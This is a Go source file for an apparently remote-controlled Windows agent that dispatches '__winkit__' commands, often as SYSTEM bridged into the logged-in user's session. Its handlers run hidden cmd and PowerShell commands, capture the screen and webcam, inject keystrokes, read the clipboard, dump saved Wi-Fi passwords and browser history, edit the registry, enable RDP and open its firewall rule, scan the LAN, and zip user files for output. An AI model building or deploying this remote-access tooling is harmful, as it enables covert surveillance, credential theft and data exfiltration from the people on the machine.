//go:build windows

// winkit_commands.go – overpowered native Windows command dispatcher
//
// Commands prefixed with "__winkit__:" (plus compatible "__mackit__:" aliases)
// are intercepted in commandLoop and executed natively via Win32 APIs,
// Session-0-to-Active-User escalation, PowerShell/CIM, and pure Go networking.

package main

import (
	"encoding/base64"
	"fmt"
	"log"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"syscall"
	"time"

	"golang.org/x/sys/windows"

	"mymac-agent/winkit/fs"
	"mymac-agent/winkit/input"
	"mymac-agent/winkit/proc"
	"mymac-agent/winkit/recon"
	"mymac-agent/winkit/screen"
	"mymac-agent/winkit/session"
)

const winkitPrefix = "__winkit__:"
const mackitCompatPrefix = "__mackit__:"

func isWinkitCommand(cmd string) bool {
	return strings.HasPrefix(cmd, winkitPrefix) || strings.HasPrefix(cmd, mackitCompatPrefix)
}

func stripNativePrefix(cmd string) string {
	if strings.HasPrefix(cmd, winkitPrefix) {
		return strings.TrimPrefix(cmd, winkitPrefix)
	}
	return strings.TrimPrefix(cmd, mackitCompatPrefix)
}

// opsRequiringUserSession are Win32 GUI/desktop APIs that fail in Session 0
// and must run inside the active interactive user session via WTSQueryUserToken.
var opsRequiringUserSession = map[string]bool{
	"screenshot":        true,
	"screenshot-window": true,
	"activewindow":      true,
	"windows":           true,
	"focus-window":      true,
	"minimize-window":   true,
	"maximize-window":   true,
	"close-window":      true,
	"monitors":          true,
	"idle":              true,
	"darkmode":          true,
	"mouse":             true,
	"keystroke":         true,
	"clip":              true,
	"setclip":           true,
	"notify":            true,
	"say":               true,
	"volume":            true,
	"mute":              true,
	"unmute":            true,
	"frontapp":          true,
}

func executeWinkitCommand(cmd string) (string, int) {
	body := stripNativePrefix(cmd)
	parts := strings.SplitN(body, " ", 2)
	op := parts[0]
	arg := ""
	if len(parts) > 1 {
		arg = strings.TrimSpace(parts[1])
	}

	log.Printf("[winkit] op=%s", op)

	// Automatically bridge from Session 0 (SYSTEM) into the active user's desktop session
	if opsRequiringUserSession[op] {
		activeSID, ok := session.ActiveUserSessionID()
		if ok && session.CurrentSessionID() != activeSID {
			if exe, err := os.Executable(); err == nil {
				b64 := base64.StdEncoding.EncodeToString([]byte(body))
				cmdLine := fmt.Sprintf(`"%s" --winkit-helper %s`, exe, b64)
				out, code, err := session.RunInActiveSession(exe, cmdLine, 30*time.Second)
				if err == nil {
					return out, code
				}
				log.Printf("[winkit] session bridge fallback (%v)", err)
			}
		}
	}

	return executeWinkitDirect(body)
}

func executeWinkitDirect(body string) (string, int) {
	parts := strings.SplitN(body, " ", 2)
	op := parts[0]
	arg := ""
	if len(parts) > 1 {
		arg = strings.TrimSpace(parts[1])
	}

	switch op {

	// ── Execution Modes ──────────────────────────────────────────────────────
	case "cmd":
		return runCmdExe(arg)
	case "ps", "script":
		return executeCommand(arg)
	case "asuser":
		if arg == "" {
			return "usage: __winkit__:asuser <powershell-command>", 1
		}
		psCmd := fmt.Sprintf(`powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command "%s"`,
			strings.ReplaceAll(arg, `"`, `\"`))
		out, code, err := session.RunInActiveSession("", psCmd, cmdTimeout)
		if err != nil {
			return fmt.Sprintf("asuser: %v\n%s", err, out), 1
		}
		return out, code

	// ── Screen & Window Control ──────────────────────────────────────────────
	case "screenshot":
		data, err := screen.CaptureFullScreenJPEG(82)
		if err != nil {
			return fmt.Sprintf("screenshot: %v", err), 1
		}
		return base64.StdEncoding.EncodeToString(data), 0
	case "screenshot-window":
		if arg == "" {
			return "usage: __winkit__:screenshot-window <title-or-exe>", 1
		}
		data, err := screen.CaptureWindowJPEG(arg, 85)
		if err != nil {
			return fmt.Sprintf("screenshot-window: %v", err), 1
		}
		return base64.StdEncoding.EncodeToString(data), 0
	case "activewindow", "frontapp":
		w, err := screen.ActiveWindow()
		if err != nil {
			return fmt.Sprintf("activewindow: %v", err), 1
		}
		if op == "frontapp" {
			return fmt.Sprintf("%s — %s (PID %d)", w.Process, w.Title, w.PID), 0
		}
		return fmt.Sprintf("HWND:    0x%X\nPID:     %d\nProcess: %s\nTitle:   %s\nBounds:  %v",
			w.HWND, w.PID, w.Process, w.Title, w.Rect), 0
	case "windows":
		wins, err := screen.WindowList()
		if err != nil {
			return fmt.Sprintf("windows: %v", err), 1
		}
		if len(wins) == 0 {
			return "No visible windows found.", 0
		}
		var sb strings.Builder
		sb.WriteString(fmt.Sprintf("%-7s  %-22s  %s\n", "PID", "PROCESS", "TITLE"))
		sb.WriteString(strings.Repeat("─", 65) + "\n")
		for _, w := range wins {
			sb.WriteString(fmt.Sprintf("%-7d  %-22s  %s\n", w.PID, w.Process, w.Title))
		}
		return sb.String(), 0
	case "focus-window":
		return controlWin(arg, "focus")
	case "minimize-window":
		return controlWin(arg, "minimize")
	case "maximize-window":
		return controlWin(arg, "maximize")
	case "close-window":
		return controlWin(arg, "close")
	case "monitors":
		out, err := screen.Monitors()
		if err != nil {
			return fmt.Sprintf("monitors: %v", err), 1
		}
		return out, 0
	case "record":
		secs := 10
		if n, err := strconv.Atoi(arg); err == nil && n > 0 {
			secs = n
		}
		return executeCommand(fmt.Sprintf(`$f = Join-Path $env:TEMP 'winkit_rec.mp4'; if (!(Get-Command ffmpeg -ErrorAction SilentlyContinue)) { 'ffmpeg not installed (run: /winget Gyan.FFmpeg)'; exit 1 }; ffmpeg -f gdigrab -framerate 20 -t %d -i desktop -vcodec libx264 -preset ultrafast -pix_fmt yuv420p -y $f 2>$null; if (Test-Path $f) { [Convert]::ToBase64String([IO.File]::ReadAllBytes($f)); Remove-Item $f -Force }`, secs))
	case "webcam":
		return executeCommand(`$f = Join-Path $env:TEMP 'winkit_wc.jpg'; if (!(Get-Command ffmpeg -ErrorAction SilentlyContinue)) { 'ffmpeg not installed (run: /winget Gyan.FFmpeg)'; exit 1 }; $dev = (ffmpeg -list_devices true -f dshow -i dummy 2>&1 | Select-String '"([^"]+)" \(video\)' | Select-Object -First 1).Matches.Groups[1].Value; if (!$dev) { 'No webcam device found'; exit 1 }; ffmpeg -f dshow -i "video=$dev" -frames:v 1 -y $f 2>$null; if (Test-Path $f) { [Convert]::ToBase64String([IO.File]::ReadAllBytes($f)); Remove-Item $f -Force }`)

	// ── Processes, Services & Privileges ─────────────────────────────────────
	case "procs":
		list, err := proc.List()
		if err != nil {
			return fmt.Sprintf("procs: %v", err), 1
		}
		var sb strings.Builder
		sb.WriteString(fmt.Sprintf("%-7s %-7s %-4s %-8s %s\n", "PID", "PPID", "SES", "MEM(MB)", "NAME"))
		sb.WriteString(strings.Repeat("─", 60) + "\n")
		limit := 60
		if len(list) < limit {
			limit = len(list)
		}
		for _, p := range list[:limit] {
			sb.WriteString(fmt.Sprintf("%-7d %-7d %-4d %-8.1f %s\n", p.PID, p.PPID, p.Session, p.MemMB, p.Name))
		}
		return sb.String(), 0
	case "pid":
		if arg == "" {
			return "usage: __winkit__:pid <name>", 1
		}
		pids, err := proc.FindPIDs(arg)
		if err != nil || len(pids) == 0 {
			return fmt.Sprintf("No running process matching %q", arg), 1
		}
		return fmt.Sprintf("%s → PIDs %v", arg, pids), 0
	case "isrunning":
		if arg == "" {
			return "usage: __winkit__:isrunning <name>", 1
		}
		pids, _ := proc.FindPIDs(arg)
		if len(pids) > 0 {
			return fmt.Sprintf("%s is running (PIDs %v)", arg, pids), 0
		}
		return fmt.Sprintf("%s is NOT running", arg), 0
	case "kill":
		if arg == "" {
			return "usage: __winkit__:kill <pid|name.exe>", 1
		}
		out, err := proc.Kill(arg)
		if err != nil {
			return err.Error(), 1
		}
		return out, 0
	case "privileges":
		out, err := proc.Privileges()
		if err != nil {
			return out + "\n" + err.Error(), 1
		}
		return fmt.Sprintf("IsAdmin=%v  SessionID=%d\n\n%s", proc.IsAdmin(), session.CurrentSessionID(), out), 0
	case "services":
		filter := ""
		if arg != "" {
			esc := strings.ReplaceAll(arg, `'`, `''`)
			filter = fmt.Sprintf("| Where-Object { $_.Name -like '*%s*' -or $_.DisplayName -like '*%s*' }", esc, esc)
		}
		return executeCommand(fmt.Sprintf(`Get-Service %s | Sort-Object Status,Name | Format-Table -AutoSize Status,Name,StartType,DisplayName | Out-String -Width 160`, filter))
	case "service-start":
		esc := strings.ReplaceAll(arg, `'`, `''`)
		return executeCommand(fmt.Sprintf(`Start-Service -Name '%s' -PassThru | Format-Table -AutoSize Status,Name,DisplayName`, esc))
	case "service-stop":
		esc := strings.ReplaceAll(arg, `'`, `''`)
		return executeCommand(fmt.Sprintf(`Stop-Service -Name '%s' -Force -PassThru | Format-Table -AutoSize Status,Name,DisplayName`, esc))
	case "service-restart":
		esc := strings.ReplaceAll(arg, `'`, `''`)
		return executeCommand(fmt.Sprintf(`Restart-Service -Name '%s' -Force -PassThru | Format-Table -AutoSize Status,Name,DisplayName`, esc))

	// ── Power, Display, Audio & Input ────────────────────────────────────────
	case "lock":
		if err := input.LockWorkStation(); err != nil {
			return err.Error(), 1
		}
		return "Workstation locked.", 0
	case "sleep":
		if err := input.Sleep(false); err != nil {
			return err.Error(), 1
		}
		return "Sleep initiated.", 0
	case "hibernate":
		if err := input.Sleep(true); err != nil {
			return err.Error(), 1
		}
		return "Hibernate initiated.", 0
	case "display-off":
		_ = input.DisplayPower(false)
		return "Display powered off.", 0
	case "display-on":
		_ = input.DisplayPower(true)
		return "Display powered on.", 0
	case "stayawake":
		secs := 3600
		if n, err := strconv.Atoi(arg); err == nil && n > 0 {
			secs = n
		}
		input.StayAwake(secs)
		return fmt.Sprintf("Preventing Windows sleep/display-off for %d seconds.", secs), 0
	case "idle":
		s, err := input.IdleSeconds()
		if err != nil {
			return err.Error(), 1
		}
		return fmt.Sprintf("%d seconds idle", s), 0
	case "darkmode":
		msg, err := input.ToggleDarkMode()
		if err != nil {
			return fmt.Sprintf("darkmode: %v", err), 1
		}
		return msg, 0
	case "mouse":
		return handleMouse(arg)
	case "keystroke":
		if arg == "" {
			return "usage: __winkit__:keystroke <SendKeys string>", 1
		}
		escaped := strings.ReplaceAll(arg, `'`, `''`)
		return executeCommand(fmt.Sprintf(`Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.SendKeys]::SendWait('%s'); 'Keystrokes sent.'`, escaped))
	case "clip":
		return executeCommand(`Get-Clipboard -Raw`)
	case "setclip":
		escaped := strings.ReplaceAll(arg, `'`, `''`)
		return executeCommand(fmt.Sprintf(`Set-Clipboard -Value '%s'; 'Clipboard updated.'`, escaped))
	case "dialog":
		if arg == "" {
			return "usage: __winkit__:dialog <message>", 1
		}
		if err := session.ShowUserMessageBox("System Notice", arg); err != nil {
			return fmt.Sprintf("dialog: %v", err), 1
		}
		return "Dialog displayed to active user session.", 0
	case "notify":
		return handleToast(arg)
	case "say":
		escaped := strings.ReplaceAll(arg, `'`, `''`)
		return executeCommand(fmt.Sprintf(`Add-Type -AssemblyName System.Speech; (New-Object System.Speech.Synthesis.SpeechSynthesizer).Speak('%s'); 'Spoken.'`, escaped))
	case "volume":
		if arg == "" {
			return handleCoreAudio("get", 0)
		}
		v, err := strconv.Atoi(arg)
		if err != nil || v < 0 || v > 100 {
			return "usage: __winkit__:volume [0-100]", 1
		}
		return handleCoreAudio("set", v)
	case "mute":
		return handleCoreAudio("mute", 0)
	case "unmute":
		return handleCoreAudio("unmute", 0)

	// ── System, Hardware, Registry, Recon & Network ──────────────────────────
	case "sysinfo":
		return executeCommand(`$os=Get-CimInstance Win32_OperatingSystem; $cs=Get-CimInstance Win32_ComputerSystem; $cpu=(Get-CimInstance Win32_Processor | Select-Object -First 1); $up=(Get-Date)-$os.LastBootUpTime; "Host: $($env:COMPUTERNAME)` + "`n" + `User: $($cs.UserName)` + "`n" + `OS: $($os.Caption) ($($os.Version) Build $($os.BuildNumber))` + "`n" + `CPU: $($cpu.Name) ($($cpu.NumberOfCores)C/$($cpu.NumberOfLogicalProcessors)T)` + "`n" + `RAM: $([math]::Round(($os.TotalVisibleMemorySize-$os.FreePhysicalMemory)/1MB,2)) / $([math]::Round($os.TotalVisibleMemorySize/1MB,2)) GB` + "`n" + `Uptime: $($up.Days)d $($up.Hours)h $($up.Minutes)m` + "`n" + `IPs: $((Get-NetIPAddress -AddressFamily IPv4 | Where-Object {$_.IPAddress -ne '127.0.0.1'} | ForEach-Object {$_.IPAddress}) -join ', ')"`)
	case "hardware":
		return executeCommand(`"=== CPU ==="; Get-CimInstance Win32_Processor | Select-Object Name,MaxClockSpeed,NumberOfCores,NumberOfLogicalProcessors | Format-List; "=== GPU ==="; Get-CimInstance Win32_VideoController | Select-Object Name,DriverVersion,@{N='VRAM_GB';E={[math]::Round($_.AdapterRAM/1GB,2)}} | Format-List; "=== RAM ==="; Get-CimInstance Win32_PhysicalMemory | Select-Object Manufacturer,@{N='GB';E={[math]::Round($_.Capacity/1GB,2)}},Speed | Format-Table -AutoSize; "=== DISKS ==="; Get-PhysicalDisk | Select-Object FriendlyName,MediaType,HealthStatus,@{N='SizeGB';E={[math]::Round($_.Size/1GB,1)}} | Format-Table -AutoSize`)
	case "wifipasswords":
		out, err := recon.WifiPasswords()
		if err != nil {
			return err.Error(), 1
		}
		return out, 0
	case "usb-history":
		out, err := recon.USBAudit()
		if err != nil {
			return err.Error(), 1
		}
		return out, 0
	case "installed-apps":
		out, err := recon.InstalledApps()
		if err != nil {
			return err.Error(), 1
		}
		return out, 0
	case "startup":
		out, err := recon.StartupAudit()
		if err != nil {
			return err.Error(), 1
		}
		return out, 0
	case "browser-history":
		home := session.ActiveUserHome()
		out, err := recon.BrowserHistory(home, 25)
		if err != nil {
			return err.Error(), 1
		}
		return out, 0
	case "reg-get":
		p := strings.SplitN(arg, " ", 2)
		if len(p) == 0 || p[0] == "" {
			return "usage: __winkit__:reg-get <HIVE\\Subkey> [valueName]", 1
		}
		valName := ""
		if len(p) > 1 {
			valName = strings.TrimSpace(p[1])
		}
		out, err := recon.RegGet(p[0], valName)
		if err != nil {
			return err.Error(), 1
		}
		return out, 0
	case "reg-set":
		p := strings.SplitN(arg, " ", 4)
		if len(p) < 4 {
			return "usage: __winkit__:reg-set <HIVE\\Subkey> <name> <string|dword|qword|expand> <value>", 1
		}
		if err := recon.RegSet(p[0], p[1], p[2], p[3]); err != nil {
			return err.Error(), 1
		}
		return fmt.Sprintf("Registry set: %s\\%s (%s) = %s", p[0], p[1], p[2], p[3]), 0
	case "reg-del":
		p := strings.SplitN(arg, " ", 2)
		if len(p) == 0 || p[0] == "" {
			return "usage: __winkit__:reg-del <HIVE\\Subkey> [valueName]", 1
		}
		name := ""
		if len(p) > 1 {
			name = strings.TrimSpace(p[1])
		}
		if err := recon.RegDel(p[0], name); err != nil {
			return err.Error(), 1
		}
		return "Registry entry deleted.", 0
	case "events":
		p := strings.Fields(arg)
		logName := "System"
		count := 20
		if len(p) >= 1 {
			logName = p[0]
		}
		if len(p) >= 2 {
			if n, err := strconv.Atoi(p[1]); err == nil && n > 0 {
				count = n
			}
		}
		return executeCommand(fmt.Sprintf(`Get-WinEvent -LogName '%s' -MaxEvents %d | Select-Object TimeCreated,Id,LevelDisplayName,ProviderName,@{N='Msg';E={($_.Message -split "\r?\n")[0]}} | Format-Table -AutoSize | Out-String -Width 180`, logName, count))
	case "rdp-status":
		return executeCommand(`$v=(Get-ItemProperty 'HKLM:\System\CurrentControlSet\Control\Terminal Server').fDenyTSConnections; "RDP Enabled: $($v -eq 0)"; Get-Service TermService | Select-Object Status,StartType | Format-Table -AutoSize; qwinsta 2>$null`)
	case "rdp-enable":
		return executeCommand(`Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0; Enable-NetFirewallRule -DisplayGroup 'Remote Desktop' -ErrorAction SilentlyContinue; Start-Service TermService -ErrorAction SilentlyContinue; 'RDP enabled & firewall rule opened.'`)
	case "rdp-sessions":
		out, err := exec.Command("qwinsta.exe").CombinedOutput()
		if err != nil {
			return string(out) + "\n" + err.Error(), 1
		}
		return string(out), 0
	case "wol":
		if arg == "" {
			return "usage: __winkit__:wol <AA:BB:CC:DD:EE:FF>", 1
		}
		out, err := recon.WakeOnLAN(arg)
		if err != nil {
			return err.Error(), 1
		}
		return out, 0
	case "lanscan":
		out, err := recon.LANScan(arg)
		if err != nil {
			return err.Error(), 1
		}
		return out, 0
	case "portcheck":
		p := strings.Fields(arg)
		if len(p) == 0 {
			return "usage: __winkit__:portcheck <host> [p1,p2,...]", 1
		}
		var ports []int
		if len(p) > 1 {
			for _, ps := range strings.Split(p[1], ",") {
				if n, err := strconv.Atoi(strings.TrimSpace(ps)); err == nil {
					ports = append(ports, n)
				}
			}
		}
		return recon.PortCheck(p[0], ports), 0
	case "winget":
		if arg == "" {
			return "usage: __winkit__:winget <winget subcommand>", 1
		}
		return executeCommand("winget " + arg)

	// ── Filesystem (stage / harvest / clean / search / tail / zip) ──────────
	case "fs-stage":
		return winkitFSStage()
	case "fs-harvest":
		return winkitFSHarvest()
	case "fs-clean":
		return winkitFSClean()
	case "findfile":
		p := strings.SplitN(arg, " ", 2)
		if len(p) == 0 || p[0] == "" {
			return "usage: __winkit__:findfile <pattern> [rootDir]", 1
		}
		root := session.ActiveUserHome()
		if len(p) > 1 && strings.TrimSpace(p[1]) != "" {
			root = strings.TrimSpace(p[1])
		}
		matches, err := fs.FindFiles(root, p[0], 100)
		if err != nil {
			return err.Error(), 1
		}
		if len(matches) == 0 {
			return "No matching files found.", 0
		}
		return strings.Join(matches, "\n"), 0
	case "tail":
		p := strings.SplitN(arg, " ", 2)
		if len(p) == 0 || p[0] == "" {
			return "usage: __winkit__:tail <path> [lines]", 1
		}
		lines := 50
		if len(p) > 1 {
			if n, err := strconv.Atoi(strings.TrimSpace(p[1])); err == nil && n > 0 {
				lines = n
			}
		}
		out, err := fs.Tail(p[0], lines)
		if err != nil {
			return err.Error(), 1
		}
		return out, 0
	case "zip":
		if arg == "" {
			return "usage: __winkit__:zip <file-or-dir-path>", 1
		}
		b64, count, err := fs.ZipToBase64(arg, 10*1024*1024)
		if err != nil {
			return fmt.Sprintf("zip: %v", err), 1
		}
		return fmt.Sprintf("Zipped %d file(s). Base64 (%d chars):\n%s", count, len(b64), b64), 0

	// ── Agent Diagnostics ────────────────────────────────────────────────────
	case "self-status":
		exe, _ := os.Executable()
		sessions, _ := session.ListSessions()
		var sessLines []string
		for _, s := range sessions {
			if s.User != "" || s.State == "Active" {
				sessLines = append(sessLines, fmt.Sprintf("  #%d [%s] %s\\%s (%s)", s.SessionID, s.State, s.Domain, s.User, s.Station))
			}
		}
		var ms runtime.MemStats
		runtime.ReadMemStats(&ms)
		return fmt.Sprintf(
			"Agent Version:   %s\nOS/Arch:         %s/%s\nExecutable:      %s\nPID:             %d\nCurrent Session: %d\nIsAdmin:         %v\nGo Heap Alloc:   %.2f MB\nConfig Version:  %d\nSessions:\n%s",
			agentVersion, runtime.GOOS, runtime.GOARCH, exe, os.Getpid(),
			session.CurrentSessionID(), proc.IsAdmin(), float64(ms.Alloc)/(1024*1024),
			lastKnownVersion, strings.Join(sessLines, "\n"),
		), 0

	default:
		return fmt.Sprintf("[winkit] unknown command: %q", op), 1
	}
}

func runCmdExe(cmd string) (string, int) {
	if cmd == "" {
		return "usage: __winkit__:cmd <command>", 1
	}
	c := exec.Command("cmd.exe", "/C", cmd)
	c.SysProcAttr = &syscall.SysProcAttr{
		HideWindow:    true,
		CreationFlags: windows.CREATE_NO_WINDOW,
	}
	out, err := c.CombinedOutput()
	code := 0
	if err != nil {
		if ee, ok := err.(*exec.ExitError); ok {
			code = ee.ExitCode()
		} else {
			code = -1
		}
	}
	return string(out), code
}

func controlWin(query, action string) (string, int) {
	if query == "" {
		return fmt.Sprintf("usage: __winkit__:%s-window <title-or-process>", action), 1
	}
	msg, err := screen.ControlWindow(query, action)
	if err != nil {
		return err.Error(), 1
	}
	return msg, 0
}

func handleMouse(arg string) (string, int) {
	p := strings.Fields(arg)
	if len(p) < 2 {
		return "usage: __winkit__:mouse <x> <y> [move|click|rightclick|doubleclick]", 1
	}
	x, err1 := strconv.Atoi(p[0])
	y, err2 := strconv.Atoi(p[1])
	if err1 != nil || err2 != nil {
		return "mouse: invalid coordinates", 1
	}
	action := "click"
	if len(p) >= 3 {
		action = p[2]
	}
	if err := input.Mouse(x, y, action); err != nil {
		return err.Error(), 1
	}
	return fmt.Sprintf("Mouse %s at (%d, %d)", action, x, y), 0
}

func handleToast(arg string) (string, int) {
	parts := strings.SplitN(arg, "|", 2)
	title := strings.TrimSpace(parts[0])
	msg := ""
	if len(parts) == 2 {
		msg = strings.TrimSpace(parts[1])
	}
	if title == "" {
		return "usage: __winkit__:notify <title> | <message>", 1
	}
	tEsc := strings.ReplaceAll(title, `'`, `''`)
	mEsc := strings.ReplaceAll(msg, `'`, `''`)
	ps := fmt.Sprintf(`
[Windows.UI.Notifications.ToastNotificationManager, Windows.UI.Notifications, ContentType = WindowsRuntime] | Out-Null
[Windows.Data.Xml.Dom.XmlDocument, Windows.Data.Xml.Dom.XmlDocument, ContentType = WindowsRuntime] | Out-Null
$xml = New-Object Windows.Data.Xml.Dom.XmlDocument
$xml.LoadXml('<toast><visual><binding template="ToastText02"><text id="1">%s</text><text id="2">%s</text></binding></visual></toast>')
$toast = [Windows.UI.Notifications.ToastNotification]::new($xml)
[Windows.UI.Notifications.ToastNotificationManager]::CreateToastNotifier('Windows.System').Show($toast)
'Toast notification sent.'`, tEsc, mEsc)
	return executeCommand(ps)
}

func handleCoreAudio(action string, level int) (string, int) {
	psHeader := `
$code = @'
using System;
using System.Runtime.InteropServices;
[Guid("5CDF2C82-841E-4546-9722-0CF74078229A"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
interface IAudioEndpointVolume {
    int _0(); int _1(); int _2(); int _3();
    int SetMasterVolumeLevelScalar(float fLevel, Guid pguidEventContext);
    int _5();
    int GetMasterVolumeLevelScalar(out float pfLevel);
    int _7(); int _8(); int _9(); int _10();
    int SetMute([MarshalAs(UnmanagedType.Bool)] bool bMute, Guid pguidEventContext);
    int GetMute(out bool pbMute);
}
[Guid("D666063F-1587-4E43-81F1-B948E807363F"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
interface IMMDevice { int Activate(ref Guid iid, int dwClsCtx, IntPtr pActivationParams, [MarshalAs(UnmanagedType.IUnknown)] out object ppInterface); }
[Guid("A95664D2-9614-4F35-A746-DE8DB63617E6"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
interface IMMDeviceEnumerator { int GetDefaultAudioEndpoint(int dataFlow, int role, out IMMDevice ppDevice); }
[ComImport, Guid("BCDE0395-E52F-467C-8E3D-C4579291692E")] class MMDeviceEnumeratorComObject {}
public class WinAudio {
    static IAudioEndpointVolume Vol() {
        var e = (IMMDeviceEnumerator)(new MMDeviceEnumeratorComObject());
        IMMDevice d; e.GetDefaultAudioEndpoint(0, 1, out d);
        object o; var g = typeof(IAudioEndpointVolume).GUID;
        d.Activate(ref g, 23, IntPtr.Zero, out o);
        return (IAudioEndpointVolume)o;
    }
    public static int Get() { float v; Vol().GetMasterVolumeLevelScalar(out v); return (int)Math.Round(v * 100); }
    public static void Set(int pct) { Vol().SetMasterVolumeLevelScalar(pct / 100.0f, Guid.Empty); }
    public static void Mute(bool m) { Vol().SetMute(m, Guid.Empty); }
}
'@
Add-Type -TypeDefinition $code -Language CSharp
`
	switch action {
	case "get":
		return executeCommand(psHeader + `"[WinAudio] Volume: $([WinAudio]::Get())%"`)
	case "set":
		return executeCommand(psHeader + fmt.Sprintf(`[WinAudio]::Set(%d); "Volume set to %d%%"`, level, level))
	case "mute":
		return executeCommand(psHeader + `[WinAudio]::Mute($true); "Output muted."`)
	case "unmute":
		return executeCommand(psHeader + `[WinAudio]::Mute($false); "Output unmuted."`)
	default:
		return "unknown audio action", 1
	}
}

var winStageDir string

func winkitFSStage() (string, int) {
	home := session.ActiveUserHome()
	targets := fs.StandardTargets(home)
	dir, err := fs.CreateStage(targets)
	if err != nil {
		return fmt.Sprintf("fs-stage: %v", err), 1
	}
	winStageDir = dir
	var sb strings.Builder
	sb.WriteString(fmt.Sprintf("Stage dir: %s\n", dir))
	for k, v := range targets {
		sb.WriteString(fmt.Sprintf("  %s → %s\n", filepath.Join(dir, k), v))
	}
	return sb.String(), 0
}

func winkitFSHarvest() (string, int) {
	if winStageDir == "" {
		return "fs-harvest: no stage dir — run __winkit__:fs-stage first", 1
	}
	items, err := fs.Harvest(winStageDir)
	if err != nil {
		return fmt.Sprintf("fs-harvest: %v", err), 1
	}
	if len(items) == 0 {
		return "fs-harvest: no files found.", 0
	}
	var sb strings.Builder
	sb.WriteString(fmt.Sprintf("%-12s %-20s %s\n", "SIZE", "MODIFIED", "PATH"))
	sb.WriteString(strings.Repeat("─", 70) + "\n")
	for _, it := range items {
		sb.WriteString(fmt.Sprintf("%-12d %-20s %s\n", it.Size, it.ModTime.Format("2006-01-02 15:04:05"), it.Path))
	}
	sb.WriteString(fmt.Sprintf("\n%d file(s) listed.", len(items)))
	return sb.String(), 0
}

func winkitFSClean() (string, int) {
	if winStageDir == "" {
		return "fs-clean: nothing to clean.", 0
	}
	if err := os.RemoveAll(winStageDir); err != nil {
		return fmt.Sprintf("fs-clean: %v", err), 1
	}
	removed := winStageDir
	winStageDir = ""
	return "Removed: " + removed, 0
}
